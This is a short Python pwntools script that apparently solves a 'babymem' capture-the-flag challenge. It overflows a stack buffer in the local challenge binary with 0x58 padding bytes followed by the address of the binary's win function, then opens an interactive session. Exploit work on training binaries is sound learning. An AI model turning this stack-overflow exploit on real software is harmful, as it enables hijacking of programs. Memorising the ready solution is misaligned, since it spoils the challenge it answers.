from pwn import *
elf = ELF('/challenge/babymem-level-1-1')
io = elf.process()
padding = 0x58

PAYLOAD = b'A'*padding + p64(elf.symbols.win)

io.recvuntil(b"Payload size: ")
io.send(str(len(PAYLOAD)).encode())
io.send(PAYLOAD)
io.interactive()